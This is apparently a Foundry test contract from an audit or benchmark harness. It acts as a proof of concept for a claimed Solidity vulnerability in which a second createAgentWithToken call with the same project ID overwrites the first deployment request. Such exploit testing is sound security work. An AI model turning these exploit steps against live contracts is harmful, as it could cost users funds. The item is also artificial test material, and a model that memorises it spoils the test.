// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L05_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        address attacker = vm.addr(0xB0B);
        _attacker(attacker);
        mockToken.mint(attacker, 1000e18);

        bytes32 pid = bytes32(uint256(1));

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 req1 = blueprint.createAgentWithToken(
            pid, "prop", address(0), "url1", address(mockToken)
        );

        vm.warp(block.timestamp + 1);

        // Claimed vulnerability: second call overwrites first request.
        // If the index is a persistent counter or the requestDeploymentID guard
        // blocks a second request, this reverts and the test fails (no vuln).
        bytes32 req2 = blueprint.createAgentWithToken(
            pid, "prop", address(0), "url2", address(mockToken)
        );
        vm.stopPrank();

        assertTrue(req1 != req2, "requests should differ");
        assertTrue(req1 != bytes32(0), "first request lost");
        assertTrue(req2 != bytes32(0), "second request lost");
    }
}
